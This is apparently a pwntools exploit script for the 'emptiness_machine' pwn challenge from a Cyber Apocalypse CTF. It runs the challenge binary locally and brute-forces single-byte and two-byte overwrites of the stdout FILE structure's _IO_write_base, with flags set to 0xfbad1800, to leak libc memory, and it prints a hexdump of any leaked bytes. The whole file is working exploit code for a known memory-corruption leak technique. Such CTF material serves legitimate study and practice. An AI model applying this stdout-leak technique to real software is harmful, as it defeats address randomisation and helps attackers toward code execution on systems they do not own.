from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

# We want to test different LSB overrides of write_base.
# Note: write_base original value is _IO_2_1_stdout_ + 0x83 = 0x204643 (offset in libc).
# If we overwrite:
# 33-byte payload: sets write_base byte 0 (LSB) to X.
# 34-byte payload: sets write_base byte 0 to X, byte 1 to Y.

fl = 0xfbad1800

print("=== Testing 33-byte payloads (overwriting 1 byte of write_base) ===")
for b in [0x00, 0x10, 0x20, 0x30, 0x40, 0x50, 0x60, 0x70, 0x80, 0x90, 0xa0, 0xb0, 0xc0, 0xd0, 0xe0, 0xf0, 0x43, 0x40]:
    # avoid whitespace bytes in payload: 0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x20
    if b in [0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x20]:
        continue
    p = process([loader, '--library-path', libc_dir, elf.path])
    p.recvuntil(b": ")
    payload = p32(fl) + p32(0) + p64(0)*3 + bytes([b])
    p.sendline(payload)
    try:
        res = p.recv(timeout=1)
        if len(res) > 175:
            print(f"[+] 33-byte payload byte={hex(b)} LEAKED {len(res)} bytes!")
            leak_data = res[175:]
            print("    Leak snippet:", repr(leak_data[:32]))
            print(hexdump(leak_data[:64]))
    except Exception as e:
        pass
    p.close()

print("\n=== Testing 34-byte payloads (overwriting 2 bytes of write_base) ===")
for b1 in [0x00, 0x40, 0x80, 0xc0]:
    for b2 in [0x44, 0x45, 0x46]: # write_base is 0x204643, byte 1 is 0x46
        p = process([loader, '--library-path', libc_dir, elf.path])
        p.recvuntil(b": ")
        payload = p32(fl) + p32(0) + p64(0)*3 + bytes([b1, b2])
        p.sendline(payload)
        try:
            res = p.recv(timeout=1)
            if len(res) > 175:
                print(f"[+] 34-byte payload bytes=({hex(b1)}, {hex(b2)}) LEAKED {len(res)} bytes!")
                leak_data = res[175:]
                print("    Leak snippet:", repr(leak_data[:32]))
                print(hexdump(leak_data[:64]))
        except Exception as e:
            pass
        p.close()
